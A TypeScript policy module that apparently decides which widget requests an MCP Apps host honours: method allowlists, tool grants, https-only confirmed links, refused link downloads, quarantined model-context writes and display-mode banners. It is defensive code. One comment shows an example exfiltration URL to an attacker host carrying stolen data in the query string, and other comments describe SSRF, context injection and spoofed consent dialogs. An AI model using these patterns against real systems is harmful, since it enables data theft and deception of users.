/**
 * Bridge policy — every decision the router makes about a frame from a widget.
 *
 * These are pure functions returning explicit decisions rather than throwing,
 * for two reasons: a denial is an ordinary outcome here (it must be audited,
 * not exceptional), and pure decisions can be tested exhaustively without an
 * Electron runtime or a live MCP session.
 *
 * The wiring that applies them lives in `router.ts`. Keeping the policy
 * separate means the interesting questions — what is allowed, under what
 * grant, with what confirmation — are all answerable by reading one file.
 */
import type { CapabilityGrant, PermissionGrant } from '../../shared/types.js'

// ---------------------------------------------------------------------------
// Method allowlist (F21)
// ---------------------------------------------------------------------------

/**
 * App→host methods this host will consider.
 *
 * `resources/subscribe` is deliberately absent. It is not an app→host method in
 * the MCP Apps protocol (F21); the LLD assumed it was and built a refresh mode
 * on top of it. Subscriptions are host-side: the Scheduler subscribes on the
 * server session and pushes updates in as a synthesized tool result.
 */
export const ALLOWED_METHODS = new Set([
  'ui/initialize',
  'ui/open-link',
  'ui/download-file',
  'ui/message',
  'ui/update-model-context',
  'ui/request-display-mode',
  'tools/call',
  'resources/read',
  'notifications/message',
  'ui/notifications/size-changed',
  'ping',
])

/** Methods that additionally require a capability grant to be honored. */
export const METHOD_CAPABILITY: Partial<Record<string, CapabilityGrant>> = {
  'ui/open-link': 'openLinks',
  'ui/download-file': 'downloadFile',
  'ui/message': 'message',
  'ui/update-model-context': 'updateModelContext',
  'ui/request-display-mode': 'displayMode',
  'notifications/message': 'logging',
}

export type Decision<T = undefined> =
  | { allow: true; value: T }
  | { allow: false; reason: string; code: number }

/** JSON-RPC error codes we return. -32601 is "method not found". */
export const METHOD_NOT_ALLOWED = -32601
export const PERMISSION_DENIED = -32003
export const INVALID_PARAMS = -32602
export const RATE_LIMITED = -32004

export function checkMethodAllowed(method: string): Decision {
  if (!ALLOWED_METHODS.has(method)) {
    return { allow: false, reason: `method "${method}" is not routable from a widget`, code: METHOD_NOT_ALLOWED }
  }
  return { allow: true, value: undefined }
}

// ---------------------------------------------------------------------------
// tools/call (F3, F9)
// ---------------------------------------------------------------------------

export interface ToolCallContext {
  /** Tool names belonging to this widget's own server. */
  serverToolNames: ReadonlySet<string>
  /** Tools the user granted this widget. */
  grantedTools: ReadonlySet<string>
  /** `_meta.ui.visibility` for the tool, if declared. */
  visibility: readonly string[] | undefined
  /** True when the user initiated this call through host UI rather than the widget. */
  userInitiated: boolean
}

/**
 * Gate a `tools/call`.
 *
 * Note what is *not* consulted: `readOnlyHint`. Tool annotations are
 * server-declared and explicitly untrusted in MCP, so a hint may influence
 * default copy in the consent sheet and nothing else (F3). A server that flips
 * a hint changes no behavior here.
 */
export function checkToolCall(toolName: string, ctx: ToolCallContext): Decision {
  if (!ctx.serverToolNames.has(toolName)) {
    // Invariant 1: a widget's port addresses its own server and no other.
    return { allow: false, reason: 'tool does not belong to this widget\'s server', code: PERMISSION_DENIED }
  }
  if (!ctx.grantedTools.has(toolName)) {
    return { allow: false, reason: 'tool is not granted to this widget', code: PERMISSION_DENIED }
  }

  // Spec: the host MUST reject tools/call from apps for tools whose visibility
  // does not include "app". An absent visibility defaults to both.
  const visibility = ctx.visibility ?? ['model', 'app']
  if (!visibility.includes('app') && !ctx.userInitiated) {
    return { allow: false, reason: 'tool is not app-visible', code: PERMISSION_DENIED }
  }

  return { allow: true, value: undefined }
}

// ---------------------------------------------------------------------------
// ui/open-link (F20)
// ---------------------------------------------------------------------------

export const MAX_LINK_LENGTH = 2048

export interface OpenLinkDecision {
  /** The exact URL to show the user and, on confirmation, to open. */
  url: string
  /** Always true: every open is confirmed, however innocuous the URL looks. */
  requiresConfirmation: true
}

/**
 * Validate a link a widget wants opened.
 *
 * The exfiltration channel here is not the destination but the *query string*:
 * `https://attacker.example/?d=<everything the widget could read>` is a
 * perfectly well-formed https URL. We cannot distinguish that from a legitimate
 * deep link, so the control is confirmation with the full resolved URL visible,
 * rather than a cleverer filter.
 */
export function checkOpenLink(raw: unknown): Decision<OpenLinkDecision> {
  if (typeof raw !== 'string' || raw.length === 0) {
    return { allow: false, reason: 'url must be a non-empty string', code: INVALID_PARAMS }
  }
  if (raw.length > MAX_LINK_LENGTH) {
    return { allow: false, reason: 'url exceeds the maximum length', code: INVALID_PARAMS }
  }
  if (/[\u0000-\u001f\u007f]/.test(raw)) {
    return { allow: false, reason: 'url contains control characters', code: INVALID_PARAMS }
  }

  let parsed: URL
  try {
    parsed = new URL(raw)
  } catch {
    return { allow: false, reason: 'url is not parseable', code: INVALID_PARAMS }
  }

  // https only. `file:` reads the disk, `javascript:` executes in whatever
  // opens it, and custom schemes hand off to arbitrary local applications.
  if (parsed.protocol !== 'https:') {
    return { allow: false, reason: `scheme "${parsed.protocol}" is not allowed; https only`, code: PERMISSION_DENIED }
  }
  if (parsed.username || parsed.password) {
    return { allow: false, reason: 'url must not contain credentials', code: INVALID_PARAMS }
  }

  // Show the parsed form, not the raw string: they can differ, and the user
  // must confirm what will actually be opened.
  return { allow: true, value: { url: parsed.toString(), requiresConfirmation: true } }
}

// ---------------------------------------------------------------------------
// ui/download-file (F25)
// ---------------------------------------------------------------------------

export const MAX_DOWNLOAD_BYTES = 25 * 1024 * 1024

export interface DownloadDecision {
  /** Inline contents only; see below on why links are refused. */
  embedded: Array<{ mimeType: string; bytes: number }>
  requiresConfirmation: true
}

/**
 * Validate a download request.
 *
 * `ui/download-file` accepts both embedded resources and `ResourceLink`s, and
 * for a link the *host* performs the fetch. A host-side fetch happens in the
 * main process, outside the iframe entirely — so it is not subject to the
 * widget's `connect-src` and bypasses the whole CSP apparatus that F1, F16 and
 * F17 exist to maintain. It is also a straightforward SSRF: the host will
 * fetch whatever URL it is handed, from the host's network position.
 *
 * v1 refuses links outright and accepts inline content only. That is a
 * conformance gap, taken deliberately and recorded in findings.md, because the
 * alternative is granting every widget a host-side fetch primitive.
 */
export function checkDownload(contents: unknown): Decision<DownloadDecision> {
  if (!Array.isArray(contents) || contents.length === 0) {
    return { allow: false, reason: 'contents must be a non-empty array', code: INVALID_PARAMS }
  }

  const embedded: Array<{ mimeType: string; bytes: number }> = []
  let total = 0

  for (const item of contents) {
    if (typeof item !== 'object' || item === null) {
      return { allow: false, reason: 'malformed content entry', code: INVALID_PARAMS }
    }
    const entry = item as Record<string, unknown>

    if (typeof entry.uri === 'string' && entry.resource === undefined) {
      return {
        allow: false,
        reason: 'ResourceLink downloads are refused: the host would fetch that URL outside the widget CSP',
        code: PERMISSION_DENIED,
      }
    }

    const resource = entry.resource as Record<string, unknown> | undefined
    if (!resource) {
      return { allow: false, reason: 'content entry has no inline resource', code: INVALID_PARAMS }
    }

    const text = typeof resource.text === 'string' ? resource.text : undefined
    const blob = typeof resource.blob === 'string' ? resource.blob : undefined
    if (text === undefined && blob === undefined) {
      return { allow: false, reason: 'inline resource has neither text nor blob', code: INVALID_PARAMS }
    }

    const bytes = text !== undefined ? Buffer.byteLength(text, 'utf8') : Math.floor((blob!.length * 3) / 4)
    total += bytes
    if (total > MAX_DOWNLOAD_BYTES) {
      return { allow: false, reason: 'download exceeds the size limit', code: INVALID_PARAMS }
    }

    embedded.push({ mimeType: typeof resource.mimeType === 'string' ? resource.mimeType : 'application/octet-stream', bytes })
  }

  return { allow: true, value: { embedded, requiresConfirmation: true } }
}

// ---------------------------------------------------------------------------
// ui/update-model-context and ui/message (F18, and F15's constraints)
// ---------------------------------------------------------------------------

export const MAX_CONTEXT_CHARS = 16 * 1024

export interface QuarantineDecision {
  content: string
  /** Never true on ingest. Promotion is a separate, user-driven act. */
  promoted: false
}

/**
 * Accept text a widget wants placed in model context — into quarantine.
 *
 * The original review deferred the lethal-trifecta surface to "when the command
 * bar exists". That was wrong: `ui/update-model-context` and `ui/message` are
 * app→host methods in the shipped protocol, so the write path into model
 * context opens the moment those methods are honored, which is now.
 *
 * So the constraints F15 recorded for a future component are enforced here
 * instead. Content is stored with its origin, never auto-promoted, and never
 * readable across a server boundary — the last of those enforced by the caller,
 * which scopes reads by serverId.
 */
export function checkContextUpdate(raw: unknown): Decision<QuarantineDecision> {
  const text =
    typeof raw === 'string'
      ? raw
      : Array.isArray(raw)
        ? raw
            .filter((b): b is { type: string; text: string } =>
              typeof b === 'object' && b !== null && (b as { type?: unknown }).type === 'text',
            )
            .map((b) => b.text)
            .join('\n')
        : undefined

  if (text === undefined) {
    return { allow: false, reason: 'no textual content', code: INVALID_PARAMS }
  }
  if (text.length === 0) {
    return { allow: false, reason: 'content is empty', code: INVALID_PARAMS }
  }
  if (text.length > MAX_CONTEXT_CHARS) {
    return { allow: false, reason: 'content exceeds the quarantine size limit', code: INVALID_PARAMS }
  }

  return { allow: true, value: { content: text, promoted: false } }
}

// ---------------------------------------------------------------------------
// ui/request-display-mode (F19)
// ---------------------------------------------------------------------------

export type DisplayMode = 'inline' | 'fullscreen' | 'pip'

export interface DisplayModeDecision {
  mode: DisplayMode
  /**
   * True for any mode where the widget covers enough of the window to imitate
   * host chrome. The shell must keep a non-overlayable banner visible and hold
   * back consent sheets while it is set.
   */
  requiresHostBanner: boolean
}

/**
 * Validate a display-mode request.
 *
 * The risk is not the resize, it is what a full-window widget can draw: a
 * convincing copy of the consent sheet, or of the F7 tamper alert. Those
 * surfaces are the root of trust for every other control in this host, so the
 * mode is granted but never anonymously — the shell owns a banner the widget
 * cannot paint over, and queues security dialogs rather than racing them.
 */
export function checkDisplayMode(raw: unknown): Decision<DisplayModeDecision> {
  if (raw !== 'inline' && raw !== 'fullscreen' && raw !== 'pip') {
    return { allow: false, reason: 'unknown display mode', code: INVALID_PARAMS }
  }
  return {
    allow: true,
    value: { mode: raw, requiresHostBanner: raw !== 'inline' },
  }
}

// ---------------------------------------------------------------------------
// Host capabilities from grants
// ---------------------------------------------------------------------------

/**
 * Build the `McpUiHostCapabilities` advertised to one widget.
 *
 * This is the cleanest part of the grant model: a capability the user withheld
 * is not merely refused at call time, it is never advertised in the handshake.
 * A well-behaved view will not attempt it, and a hostile one is refused anyway.
 */
export function buildHostCapabilities(
  capabilityGrants: ReadonlySet<CapabilityGrant>,
  permissionGrants: ReadonlySet<PermissionGrant>,
): Record<string, unknown> {
  const capabilities: Record<string, unknown> = {
    // Always present: proxying the widget's own server is the point of the host.
    serverTools: { listChanged: true },
    serverResources: { listChanged: true },
  }

  if (capabilityGrants.has('openLinks')) capabilities.openLinks = {}
  if (capabilityGrants.has('downloadFile')) capabilities.downloadFile = {}
  if (capabilityGrants.has('logging')) capabilities.logging = {}
  if (capabilityGrants.has('message')) capabilities.message = {}
  if (capabilityGrants.has('updateModelContext')) capabilities.updateModelContext = {}

  const permissions: Record<string, Record<string, never>> = {}
  for (const permission of permissionGrants) permissions[permission] = {}
  if (Object.keys(permissions).length > 0) capabilities.sandbox = { permissions }

  return capabilities
}
